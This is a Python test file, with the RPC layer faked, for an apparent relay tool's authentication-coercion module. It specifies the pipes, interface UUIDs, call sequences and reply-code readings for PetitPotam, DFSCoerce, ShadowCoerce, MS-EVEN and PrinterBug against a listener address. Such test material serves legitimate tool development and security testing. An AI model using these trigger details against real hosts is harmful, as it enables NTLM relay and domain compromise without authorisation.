"""Authentication coercion triggers, with the RPC layer faked.

No victim is contacted here. What these tests pin down is that each method binds the
documented pipes and interfaces, that every call it owns is sent and carries a path
pointing at our listener, and above all how a reply is read: a reply meaning the victim
reached for that path counts as coerced, while one meaning it refused the call does not
and moves the sweep on to the next call and the next pipe.
"""

import sys

import pytest
from impacket.dcerpc.v5 import even, rprn
from impacket.nmb import NetBIOSTimeout
from impacket.uuid import uuidtup_to_bin

from ce2t.exceptions import ConfigurationError
from ce2t.transport.relay import coerce as coercion
from ce2t.transport.relay.coerce import METHODS, coerce

PAYLOAD = {
    "address": "192.168.30.200",
    "remote_name": "DC02.lab.com",
    "domain": "lab.com",
    "username": "bwayne",
    "secret": "private-test-secret",
    "method": "password",
}
LISTENER = "192.168.30.50"
EFSR_DEDICATED = uuidtup_to_bin(("df1941c5-fe89-4e79-bf10-463657acf44d", "1.0"))
EFSR_SHARED = uuidtup_to_bin(("c681d488-d850-11d0-8c52-00c04fd90f7e", "1.0"))
DFSNM = uuidtup_to_bin(("4fc742e0-4a10-11cf-8273-00aa004ae673", "3.0"))
FSRVP = uuidtup_to_bin(("a8e0653c-2744-4389-a61d-7373df8b2292", "3.0"))
EVEN = uuidtup_to_bin(("82273fdc-e32a-18c3-3f78-827929dc23ea", "0.0"))
EFSR_PIPES = (r"\efsrpc", r"\lsarpc", r"\samr", r"\lsass", r"\netlogon")
HANDLE = b"\x01" * 20


def session_error(code):
    """A reply from the victim, of the type impacket raises for this module's calls."""
    return coercion.DCERPCSessionError(error_code=code)


# The replies the markers are built around; the comment is how impacket renders each.
BAD_NET_PATH = session_error(0x35)  # ERROR_BAD_NETPATH: reached for the path
ACCESS_DENIED = session_error(0x5)  # ERROR_ACCESS_DENIED: refused at the call
INVALID_NET_ADDR = session_error(0x6AB)  # RPC_S_INVALID_NET_ADDR
SERVER_UNAVAILABLE = session_error(0x6BA)  # RPC_S_SERVER_UNAVAILABLE
INVALID_NAME = session_error(0x7B)  # ERROR_INVALID_NAME: would not take the call
NOT_SUPPORTED = session_error(0x32)  # ERROR_NOT_SUPPORTED
UNMAPPED = session_error(0x1A)  # no name of its own, so no marker matches
# The NT-status spelling of a bad network path, which is what a domain controller's
# event log service answers with.
BAD_NETWORK_PATH = session_error(0xC00000BE)
# Not replies at all: the transport died under the call.
DEV_NOT_EXIST = session_error(0x36)  # ERROR_DEV_NOT_EXIST, the share is gone
BROKEN_PIPE = BrokenPipeError(32, "Broken pipe")
# Not a failure: the victim went quiet because it is busy reaching for the listener.
HELD_OPEN = NetBIOSTimeout()


class FakeDce:
    """Records what was bound and sent, and answers each call as the test asked."""

    def __init__(self, state, pipe):
        self._state = state
        self._pipe = pipe

    def connect(self):
        return None

    def bind(self, interface):
        error = self._state["bind_errors"].get(self._pipe)
        if error is not None:
            raise error
        self._state["bound"].append((self._pipe, interface))

    def request(self, request):
        label = type(request).__name__
        if label == "RpcOpenPrinter":
            error = self._state["handle_error"]
            if error is not None:
                raise error
            self._state["handles"].append((self._pipe, request["pPrinterName"]))
            return {"pHandle": HANDLE}
        self._state["sent"].append((self._pipe, request))
        error = self._state["reply"](label)
        if error is not None:
            raise error
        return {}

    def disconnect(self):
        self._state["disconnected"].append(self._pipe)


@pytest.fixture
def rpc(monkeypatch):
    """Replace both RPC factories and the endpoint mapper; record every attempt."""
    state = {
        "bound": [],
        "sent": [],
        "handles": [],
        "disconnected": [],
        "endpoints": [],
        "bind_errors": {},
        "handle_error": None,
        "mapper_error": None,
        "privacy": {},
        # Nothing fires unless a test says so; an unmapped reply is neither fired
        # nor a recognised refusal.
        "reply": lambda label: UNMAPPED,
    }

    def fake_smb_rpc(payload, pipe, *, privacy=True):
        assert payload is PAYLOAD
        state["privacy"][pipe] = privacy
        return object(), FakeDce(state, pipe)

    def fake_tcp_rpc(payload, interface):
        assert payload is PAYLOAD
        return object(), FakeDce(state, coercion.DYNAMIC)

    def fake_dynamic_endpoint(address, interface, timeout=5):
        state["endpoints"].append((address, interface, timeout))
        if state["mapper_error"] is not None:
            raise state["mapper_error"]
        return f"ncacn_ip_tcp:{address}[49668]"

    monkeypatch.setattr(coercion, "smb_rpc", fake_smb_rpc)
    monkeypatch.setattr(coercion, "tcp_rpc", fake_tcp_rpc)
    monkeypatch.setattr(coercion, "dynamic_endpoint", fake_dynamic_endpoint)
    return state


def only(state, method):
    """Run one method and return its single attempt."""
    attempts = coerce(PAYLOAD, LISTENER, methods=(method,))
    assert len(attempts) == 1
    return attempts[0]


def labels(state, pipe=None):
    return [
        type(request).__name__
        for sent_pipe, request in state["sent"]
        if pipe is None or sent_pipe == pipe
    ]


def pipes(state):
    return [pipe for pipe, _ in state["bound"]]


def fires_on(label_or_labels, error=BAD_NET_PATH):
    """A reply function that fires on the named call(s) and refuses everything else."""
    wanted = {label_or_labels} if isinstance(label_or_labels, str) else set(label_or_labels)
    return lambda label: error if label in wanted else INVALID_NAME


# --------------------------------------------------------------- reading the replies


def test_a_reply_meaning_the_victim_reached_for_the_path_counts_as_coerced(rpc):
    rpc["reply"] = fires_on("EfsRpcAddUsersToFile")

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is True
    assert attempt.method == "petitpotam"
    # The pipe and the call that fired, so the operator can repeat it by hand.
    assert r"\efsrpc\EfsRpcAddUsersToFile fired" in attempt.detail


def test_a_refused_call_is_not_reported_as_coerced(rpc):
    # The regression this module exists for: the call was sent and answered, but the
    # victim refused it outright and never looked at the path, so nothing was coerced.
    rpc["reply"] = lambda label: INVALID_NAME

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is False
    assert "refused" in attempt.detail


def test_a_reply_nobody_claims_is_not_reported_as_coerced(rpc):
    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is False
    # Named rather than swallowed: an unexpected status is the useful diagnostic.
    assert "EfsRpcAddUsersToFile status 0x0000001a" in attempt.detail


def test_a_call_the_victim_accepts_outright_counts_as_coerced(rpc):
    rpc["reply"] = lambda label: None

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is True
    assert "returned success" in attempt.detail


def test_the_same_reply_is_read_per_method(rpc):
    # Access denied means "refused" on MS-EFSR and "it reached for the path" on MS-DFSNM.
    rpc["reply"] = lambda label: ACCESS_DENIED

    assert only(rpc, "petitpotam").coerced is False
    assert only(rpc, "dfscoerce").coerced is True
    assert only(rpc, "shadowcoerce").coerced is True


def test_a_call_the_victim_never_answers_counts_as_coerced(rpc):
    # The case a live relay actually produces: the victim stops answering the call
    # while it reaches for the listener, so the read times out after the
    # authentication has already arrived. Reading that as a failure reports a
    # successful relay as "not coerced".
    rpc["reply"] = lambda label: HELD_OPEN

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is True
    assert "held the call open" in attempt.detail
    # It stops there rather than spending the rest of the sweep on a busy victim.
    assert len(rpc["sent"]) == 1
    assert pipes(rpc) == [r"\efsrpc"]


def test_a_held_open_call_counts_for_every_method(rpc):
    # No marker list is consulted for this, so it must not depend on the method.
    rpc["reply"] = lambda label: HELD_OPEN

    attempts = coerce(PAYLOAD, LISTENER)

    assert [a.method for a in attempts if a.coerced] == list(METHODS)


@pytest.mark.parametrize("failure", [BROKEN_PIPE, DEV_NOT_EXIST], ids=["socket", "dev_gone"])
def test_a_pipe_that_drops_the_connection_is_abandoned_not_hammered(rpc, failure):
    # The EFSRPC endpoint on a real host takes the bind and then drops the connection
    # under the first call. The nine calls after it can only fail the same way, so the
    # sweep moves to the next pipe instead of spending them.
    rpc["reply"] = lambda label: failure

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is False
    assert len(rpc["sent"]) == len(EFSR_PIPES)  # one call per pipe, not ten
    assert pipes(rpc) == list(EFSR_PIPES)


def test_a_refusal_does_not_abandon_the_pipe(rpc):
    # A refusal is a real answer from the interface, so the rest of the calls are
    # still worth sending -- which is how the only call that fires gets reached.
    rpc["reply"] = fires_on("EfsRpcOpenFileRaw")

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is True
    assert labels(rpc, r"\efsrpc")[-1] == "EfsRpcOpenFileRaw"
    assert len(rpc["sent"]) == 10


def test_a_reply_is_described_without_being_stringified(rpc):
    # Protocol exceptions can carry authentication material, so only the code is kept.
    attempt = only(rpc, "petitpotam")

    assert "status 0x" in attempt.detail
    assert PAYLOAD["secret"] not in attempt.detail


# ------------------------------------------------------------------------ PetitPotam


def test_petitpotam_sends_every_efsr_call_on_the_dedicated_endpoint(rpc):
    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is False
    assert labels(rpc, r"\efsrpc") == [
        "EfsRpcAddUsersToFile",
        "EfsRpcAddUsersToFileEx",
        "EfsRpcDecryptFileSrv",
        "EfsRpcDuplicateEncryptionInfoFile",
        "EfsRpcEncryptFileSrv",
        "EfsRpcFileKeyInfo",
        "EfsRpcQueryRecoveryAgents",
        "EfsRpcQueryUsersOnFile",
        "EfsRpcRemoveUsersFromFile",
        # Last, because this is the one CVE-2021-36942 closed.
        "EfsRpcOpenFileRaw",
    ]


def test_petitpotam_tries_every_pipe_that_exposes_the_interface(rpc):
    only(rpc, "petitpotam")

    assert pipes(rpc) == list(EFSR_PIPES)
    # The dedicated endpoint has its own interface; the rest share one.
    assert dict(rpc["bound"])[r"\efsrpc"] == EFSR_DEDICATED
    assert dict(rpc["bound"])[r"\lsarpc"] == EFSR_SHARED
    assert dict(rpc["bound"])[r"\netlogon"] == EFSR_SHARED


def test_petitpotam_stops_at_the_first_call_that_fires(rpc):
    rpc["reply"] = fires_on("EfsRpcDecryptFileSrv")

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is True
    # Nothing after it is sent, and no further pipe is opened.
    assert labels(rpc) == [
        "EfsRpcAddUsersToFile",
        "EfsRpcAddUsersToFileEx",
        "EfsRpcDecryptFileSrv",
    ]
    assert pipes(rpc) == [r"\efsrpc"]


def test_petitpotam_reaches_a_later_pipe_when_the_first_refuses_every_call(rpc):
    rpc["reply"] = lambda label: BAD_NET_PATH if label == "EfsRpcOpenFileRaw" else INVALID_NAME
    rpc["bind_errors"] = {r"\efsrpc": ACCESS_DENIED, r"\lsarpc": ACCESS_DENIED}

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is True
    assert attempt.detail.startswith(r"\samr\EfsRpcOpenFileRaw")
    assert pipes(rpc) == [r"\samr"]


def test_the_path_handed_to_the_victim_names_the_listener(rpc):
    only(rpc, "petitpotam")

    first = rpc["sent"][0][1]
    assert first["FileName"].startswith(f"\\\\{LISTENER}\\")
    assert first["FileName"].endswith("\x00")


def test_efs_is_started_before_the_interface_is_tried(rpc):
    # A host that has never used EFS does not answer MS-EFSR until the mapper is asked.
    only(rpc, "petitpotam")

    assert rpc["endpoints"] == [(PAYLOAD["address"], coercion.EFSR_TCP, 1)]


def test_an_unreachable_mapper_does_not_stop_petitpotam(rpc):
    rpc["mapper_error"] = OSError("no route to port 135")
    rpc["reply"] = fires_on("EfsRpcEncryptFileSrv")

    assert only(rpc, "petitpotam").coerced is True


def test_only_petitpotam_asks_the_mapper(rpc):
    coerce(PAYLOAD, LISTENER, methods=("dfscoerce", "shadowcoerce", "mseven"))

    assert rpc["endpoints"] == []


# ------------------------------------------------------------------------- DFSCoerce


def test_dfscoerce_sends_every_dfsnm_call_on_netdfs(rpc):
    attempt = only(rpc, "dfscoerce")

    assert attempt.coerced is False
    assert pipes(rpc) == [r"\netdfs"]
    assert dict(rpc["bound"])[r"\netdfs"] == DFSNM
    assert labels(rpc) == [
        "NetrDfsAddStdRootForced",
        "NetrDfsAddRootTarget",
        "NetrDfsRemoveRootTarget",
        "NetrDfsManagerInitialize",
        "NetrDfsAddStdRoot",
        "NetrDfsRemoveStdRoot",
    ]


def test_dfscoerce_names_the_listener_as_the_server(rpc):
    only(rpc, "dfscoerce")

    sent = dict((type(request).__name__, request) for _, request in rpc["sent"])
    assert sent["NetrDfsRemoveStdRoot"]["ServerName"] == f"{LISTENER}\x00"
    assert sent["NetrDfsAddRootTarget"]["pDfsPath"] == f"\\\\{LISTENER}\\a\x00"


def test_dfscoerce_binds_without_asking_for_packet_privacy(rpc):
    # The DFS namespace service answers a privacy-protected bind with "authentication
    # type not recognized" and then takes no calls at all, so this method alone binds
    # on the SMB session's own authentication.
    only(rpc, "dfscoerce")

    assert rpc["privacy"] == {r"\netdfs": False}


def test_every_other_method_still_binds_with_packet_privacy(rpc):
    coerce(PAYLOAD, LISTENER, methods=("petitpotam", "shadowcoerce", "mseven"))

    assert set(rpc["privacy"].values()) == {True}


def test_dfscoerce_reads_an_invalid_network_address_as_fired(rpc):
    rpc["reply"] = fires_on("NetrDfsAddStdRootForced", error=INVALID_NET_ADDR)

    assert only(rpc, "dfscoerce").coerced is True


def test_dfscoerce_counts_a_not_supported_reply_as_a_refusal(rpc):
    rpc["reply"] = lambda label: NOT_SUPPORTED

    attempt = only(rpc, "dfscoerce")

    assert attempt.coerced is False
    assert "all 6 calls refused" in attempt.detail


# ----------------------------------------------------------------------- ShadowCoerce


def test_shadowcoerce_binds_the_file_server_vss_interface(rpc):
    attempt = only(rpc, "shadowcoerce")

    assert attempt.coerced is False
    assert pipes(rpc) == [r"\Fssagentrpc"]
    assert dict(rpc["bound"])[r"\Fssagentrpc"] == FSRVP
    assert labels(rpc) == ["IsPathShadowCopied", "IsPathSupported"]
    assert rpc["sent"][0][1]["ShareName"] == f"{LISTENER}\x00"


def test_shadowcoerce_is_one_of_the_methods_tried_by_default():
    assert "shadowcoerce" in METHODS


# ---------------------------------------------------------------------------- MS-EVEN


def test_mseven_opens_a_backup_log_on_the_listener(rpc):
    attempt = only(rpc, "mseven")

    assert attempt.coerced is False
    assert pipes(rpc) == [r"\eventlog"]
    assert dict(rpc["bound"])[r"\eventlog"] == EVEN
    request = rpc["sent"][0][1]
    assert isinstance(request, even.ElfrOpenBELW) and request.opnum == 9
    assert request["BackupFileName"].startswith(f"\\??\\UNC\\{LISTENER}\\")
    # The request must serialize: a wrong field type only shows when it is packed.
    assert LISTENER.encode("utf-16-le") in request.getData()


def test_mseven_reads_the_nt_status_spelling_of_a_bad_path_as_fired(rpc):
    # What a real domain controller answers: the Win32 name never appears, so matching
    # only ERROR_BAD_NETPATH would report a coercion that fired as a failure.
    rpc["reply"] = fires_on("ElfrOpenBELW", error=BAD_NETWORK_PATH)

    attempt = only(rpc, "mseven")

    assert attempt.coerced is True
    assert "status 0xc00000be" in attempt.detail


def test_mseven_reads_a_disconnected_path_as_fired(rpc):
    rpc["reply"] = fires_on(
        "ElfrOpenBELW", error=coercion.DCERPCSessionError(error_code=0xC000003A)
    )

    assert only(rpc, "mseven").coerced is True


# ------------------------------------------------------------------------- PrinterBug


def test_printerbug_opens_a_handle_for_each_notification_call(rpc):
    attempt = only(rpc, "printerbug")

    assert attempt.coerced is False
    assert labels(rpc, r"\spoolss") == [
        "RpcRemoteFindFirstPrinterChangeNotificationEx",
        "RpcRemoteFindFirstPrinterChangeNotification",
    ]
    # One handle per call, opened against the victim by name: it closes the handle
    # when the call fails, so the second call cannot reuse the first one's.
    assert [name for pipe, name in rpc["handles"] if pipe == r"\spoolss"] == [
        f"\\\\{PAYLOAD['remote_name']}\x00"
    ] * 2
    notification = rpc["sent"][0][1]
    assert notification["pszLocalMachine"] == f"\\\\{LISTENER}\x00"
    assert notification["hPrinter"] == HANDLE


def test_printerbug_reads_access_denied_as_fired_but_not_a_bad_path(rpc):
    # Printing is the one method where access denied is the victim reaching out, and a
    # bad network path says nothing, so the markers are not shared with MS-EFSR.
    rpc["reply"] = lambda label: BAD_NET_PATH

    assert only(rpc, "printerbug").coerced is False

    rpc["sent"].clear()
    rpc["reply"] = lambda label: ACCESS_DENIED

    attempt = only(rpc, "printerbug")

    assert attempt.coerced is True
    assert dict(rpc["bound"])[r"\spoolss"] == rprn.MSRPC_UUID_RPRN


def test_printerbug_falls_back_to_the_interfaces_own_tcp_endpoint(rpc):
    rpc["bind_errors"] = {r"\spoolss": ACCESS_DENIED}
    rpc["reply"] = fires_on(
        "RpcRemoteFindFirstPrinterChangeNotificationEx", error=SERVER_UNAVAILABLE
    )

    attempt = only(rpc, "printerbug")

    assert attempt.coerced is True
    assert pipes(rpc) == [coercion.DYNAMIC]
    assert attempt.detail.startswith(coercion.DYNAMIC)


def test_a_printer_handle_that_cannot_be_opened_is_not_a_coercion(rpc):
    # Access denied is a fired marker for this method, but not when it comes from
    # opening the handle: the victim was never handed the listener's address.
    rpc["handle_error"] = ACCESS_DENIED

    attempt = only(rpc, "printerbug")

    assert attempt.coerced is False
    assert "not prepared" in attempt.detail
    assert rpc["sent"] == []


# ------------------------------------------------------------------- the sweep itself


def test_every_method_runs_when_none_fires(rpc):
    attempts = coerce(PAYLOAD, LISTENER)

    assert [attempt.method for attempt in attempts] == list(METHODS)
    assert all(attempt.coerced is False for attempt in attempts)


def test_a_bind_that_fails_everywhere_is_reported_per_pipe(rpc):
    rpc["bind_errors"] = dict.fromkeys(EFSR_PIPES, ACCESS_DENIED)

    attempt = only(rpc, "petitpotam")

    assert attempt.coerced is False
    assert rpc["sent"] == []
    for pipe in EFSR_PIPES:
        assert pipe in attempt.detail


def test_no_further_method_runs_once_an_authentication_arrived(rpc):
    checks = []

    def stop():
        # False before the first trigger, true afterwards: the relay got its victim.
        checks.append(1)
        return len(checks) > 1

    attempts = coerce(PAYLOAD, LISTENER, stop=stop)

    assert [attempt.method for attempt in attempts] == ["petitpotam"]


def test_the_calls_stop_mid_method_once_an_authentication_arrived(rpc):
    sent = []
    rpc["reply"] = lambda label: sent.append(label) or INVALID_NAME

    # True once the first call has gone out, so the remaining nine are not sent.
    coerce(PAYLOAD, LISTENER, methods=("petitpotam",), stop=lambda: bool(sent))

    assert sent == ["EfsRpcAddUsersToFile"]


def test_an_already_relayed_victim_triggers_nothing(rpc):
    assert coerce(PAYLOAD, LISTENER, stop=lambda: True) == ()
    assert rpc["bound"] == []


def test_each_method_is_announced_before_and_after_it_is_tried(rpc):
    lines: list[str] = []
    rpc["reply"] = fires_on("NetrDfsAddStdRootForced")

    coerce(PAYLOAD, LISTENER, methods=("dfscoerce",), announce=lines.append)

    # Before, so a slow sweep is visible; after, so its answer is too.
    assert lines == [
        "Coercing with dfscoerce",
        r"dfscoerce: coerced (\netdfs\NetrDfsAddStdRootForced fired (status 0x00000035))",
    ]


def test_a_method_that_did_not_fire_is_announced_as_not_coerced(rpc):
    rpc["bind_errors"] = {r"\netdfs": ACCESS_DENIED}
    lines: list[str] = []

    coerce(PAYLOAD, LISTENER, methods=("dfscoerce",), announce=lines.append)

    assert "not coerced" in lines[1]


def test_an_unknown_method_is_refused_before_anything_is_contacted(rpc):
    with pytest.raises(ConfigurationError, match="Unknown coercion method"):
        coerce(PAYLOAD, LISTENER, methods=("petitpotam", "coffee"))

    assert rpc["bound"] == []
    assert rpc["endpoints"] == []


def test_every_pipe_is_disconnected_once_it_is_done_with(rpc):
    only(rpc, "petitpotam")

    assert rpc["disconnected"] == list(EFSR_PIPES)


def test_every_call_has_the_response_class_impacket_looks_up(rpc):
    # impacket resolves "<Call>Response" and DCERPCSessionError in the module that
    # declares a call, on the error path as much as the success path. A call missing
    # either answers with an AttributeError instead of the victim's status, which reads
    # as a reply nobody claims -- so the method would never fire and never say why.
    coerce(PAYLOAD, LISTENER)

    for _, request in rpc["sent"]:
        module = sys.modules[type(request).__module__]
        assert hasattr(module, f"{type(request).__name__}Response")
        assert hasattr(module, "DCERPCSessionError")


def test_every_declared_call_serializes(rpc):
    # A wrong NDR field type only shows when the request is packed, and a method that
    # cannot pack its calls would look like a victim that simply refused them.
    coerce(PAYLOAD, LISTENER)

    for _, request in rpc["sent"]:
        assert LISTENER.encode("utf-16-le") in request.getData()
